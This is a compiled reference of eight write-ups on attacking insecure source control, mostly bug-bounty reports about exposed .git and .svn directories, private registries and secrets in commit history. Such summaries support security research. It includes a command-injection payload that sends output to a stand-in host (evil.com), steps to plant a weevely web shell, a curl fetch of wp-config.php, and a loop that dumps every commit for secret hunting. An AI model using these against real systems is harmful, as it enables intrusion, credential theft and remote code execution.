# Insecure SCM — Techniques

8 step-by-step write-ups.

## Recovering file contents from .git/logs/HEAD

**Target:** N/A (reference: PATT)

1. Check for 403 Forbidden or directory listing to find the `/.git/` directory
2. Git saves all information in `.git/logs/HEAD` (try lowercase `head` too)
3. Access the commit using the hash
4. Access the tree 323240a3983045cdc0dec2e88c1358e7998f2e39
5. Read the data (flag.txt)
Root cause: N/A (reference technique, no target context)

> Source: PayloadAllTheThings

---

## Gitleaks

**Target:** N/A (reference: PATT)

1. Run gitleaks against a public repository
2. Run gitleaks against a local repository already cloned into /tmp/
3. Run gitleaks against a specific Github Pull request
Root cause: N/A (reference technique, no target context)

> Source: PayloadAllTheThings

---

## Subversion — Methodology

**Target:** N/A (reference: PATT)

```powershell
curl http://blog.domain.com/.svn/text-base/wp-config.php.svn-base
```

1. Download the svn database from `http://server/path_to_vulnerable_site/.svn/wc.db`

    ```powershell
    INSERT INTO "NODES" VALUES(1,'trunk/test.txt',0,'trunk',1,'trunk/test.txt',2,'normal',NULL,NULL,'file',X'2829',NULL,'$sha1$945a60e68acc693fcb74abadb588aac1a9135f62',NULL,2,1456056344886288,'bl4de',38,1456056261000000,NULL,NULL);
    ```

2. Download interesting files
    * remove `$sha1$` prefix
    * add `.svn-base` postfix
    * use first byte from hash as a subdirectory of the `pristine/` directory (`94` in this case)
    * create complete path, which will be: `http://server/path_to_vulnerable_site/.svn/pristine/94/945a60e68acc693fcb74abadb588aac1a9135f62.svn-base`
Root cause: N/A (reference technique, no target context)

> Source: PayloadAllTheThings

---

## Hack U.S. programme: exposed .git, unauthenticated create/delete and repository disclosure

**Target:** U.S. government programme (Hack U.S.)

**Severity/Bounty:** Not stated

1. Directory-brute for `/.git/` - it is served, so reconstruct the full source including endpoints and keys.
2. From the source, find the API that creates and deletes 'frameworks'; replay both without a session and both succeed anonymously.
3. Sweep for related exposures: repository/branch disclosure, config endpoints and secrets in the recovered source.
4. Report each as a separate finding with the raw request.
Root cause: .git was left in the web root, and API endpoints that authenticate the UI do not authorize the underlying create/delete operations.

> Source: https://falcon319.medium.com/my-findings-on-hack-u-s-program-43b692a5c057

---

## Exposed .git on the Comodo forum led to source download and full forum takeover

**Target:** forums.comodo.com

**Severity/Bounty:** Not stated

1. Probe for a deployed repository: `https://forums.comodo.com/.git/config` returns the git config instead of a 404.
2. Dump the repository with `git-dumper https://forums.comodo.com/.git/ ./src` to recover the full source, history and any embedded secrets.
3. Review the dumped tree: an unauthorised shell had been left inside the exposed files.
4. Use the shell to create files and read current configuration, including live database credentials.
5. Connect to the database to demonstrate full control of the forum (users, posts, settings) - a complete takeover.
6. Report: exposed `.git`, leaked source/secrets, and the leftover web shell.
Root cause: The web root shipped the `.git` directory, so the entire repository (including secrets and a leftover web shell) was downloadable, and the shell provided a direct path to the live database.

> Source: https://maordayanofficial.medium.com/comodo-from-git-to-takeover-803ffb8b57e3

---

## From an exposed .git directory to RCE: shell_exec() behind a hardcoded secret pair ($10,000)

**Target:** Large hosting provider (redacted) - ftp-upload/sync.php

**Severity/Bounty:** USD 10000

1. Run nuclei with the full template set over the recon output (subdomains -> aquatone -> nuclei); the hit is an exposed `/.git/` directory on several hosts.
2. Dump the source instead of reporting the exposure: `git-dumper http://example.com/.git/ output`.
3. Read the recovered code: local bash scripts are invoked through `shell_exec()` to create and delete FTP users, and the `deluser` parameter reaches the shell unfiltered.
4. Note the weak gate - the request must carry two hardcoded secrets, `secret1` and `secret2` (the second SHA1-encoded) - both recoverable from the dumped source.
5. Build the request: `http://example.com/ftp-upload/sync.php?deluser=someuser&secret1=[secret1]&secret2=__[sha1(secret2)]`, with `deluser` as the injection point.
6. Validate blind first: `someusr; curl https://evil.com/$(id|base64|tr -d "\n");` - base64 makes the command output readable in your own request log.
7. The working directory is not writable, so drop the shell into `uploads/`: serve a weevely-generated payload from your own host (or an ngrok tunnel) and have the injected command fetch it there.
8. Connect to `uploads/shell.php` with weevely to demonstrate command execution, then report the chain - exposed `.git`, leaked source and secrets, and RCE - not just the directory listing.
Root cause: The web root shipped `.git`, so the full source (including the hardcoded request secrets) was downloadable, and that source revealed a shell_exec() call that interpolates the deluser parameter into a bash command without sanitisation.

> Source: https://medium.com/@levshmelevv/10-000-bounty-for-exposed-git-to-rce-304c7e1f54

---

## An exposed Verdaccio registry served the company's entire private source code

**Target:** Gaming company VDP (open scope, acquired subsidiaries)

**Severity/Bounty:** High (source code / intellectual property disclosure)

1. The scope is open (all IPs, sites, subsidiaries and acquisitions), so map the company structure first - Crunchbase shows which companies were acquired, and those are usually the least-hardened assets.
2. Standard enumeration on the acquired companies (subfinder for subdomains, dirsearch for directories, Shodan for hosts and certificates) surfaces `registry.<company>.com`.
3. The site is a Verdaccio instance - a private npm registry. Its web UI is reachable without a login and the package list is browsable.
4. The published packages are the company's private code: the sources are downloadable and were not published anywhere else (not on GitHub), so the disclosure is real intellectual-property loss.
5. Download one package as proof, then report to the VDP - do not mirror the code anywhere.
6. Takeaway: private registries (Verdaccio, Artifactory, Nexus, GitLab packages) are a standard sub-target; look for them under acquired-company domains, not just the main domain.
Root cause: A Verdaccio private npm registry was exposed without authentication and served the company's proprietary packages, so all of their private source code was downloadable.

> Source: https://medium.com/@paulo_mota/bug-bounty-como-encontrei-um-vazamento-de-c%C3%B3digo-privado-8e817c5e07e3

---

## Commit-history secret mining - 200 repos of diffs decoded into a third-party admin account

**Target:** developer-testing platform (GitHub org, main app in scope)

**Severity/Bounty:** -> (admin panel access)

1. Find the org's GitHub (200+ repositories). Everyone greps HEAD for 'API/password/secret' with gitleaks - mine the HISTORY instead: ls | while read line; do cd $line; git log | grep commit | cut -d ' ' -f2 | while read log; do git show $log; done >> Logs; cd ../; done - dumps every commit diff of every repo into one file.
2. Read the diffs to learn the DEVELOPER'S PATTERNS, not just keywords: secrets stored as PLATFORM_SOMETHING=<value> variables (platform names, not 'password'), and some values base64-encoded (export AUTH-KEY=<base64>).
3. Decode the base64 values - they resolve to live API keys for third-party platforms.
4. Identify which platform a key belongs to (here: a crash-reporting/debugging platform that runs VMs), and read that vendor's API documentation.
5. Use the found key per the vendor's API: research the team UUID, create a user with ADMIN access, then log in via the public login page - admin panel achieved without ever touching the target's main app.
6. Technique: secret-hunting yield comes from reading commit HISTORY and developer naming patterns, then chaining the leaked key into the third party's documented account-creation API.

Root cause: Valid third-party API keys persist in git commit history across the org's repositories (some merely base64-encoded), and the vendor's API allows creating admin users with a leaked key.

> Source: https://thesafdari.medium.com/how-i-got-admin-panel-without-opening-the-target-8ca4a2c219be
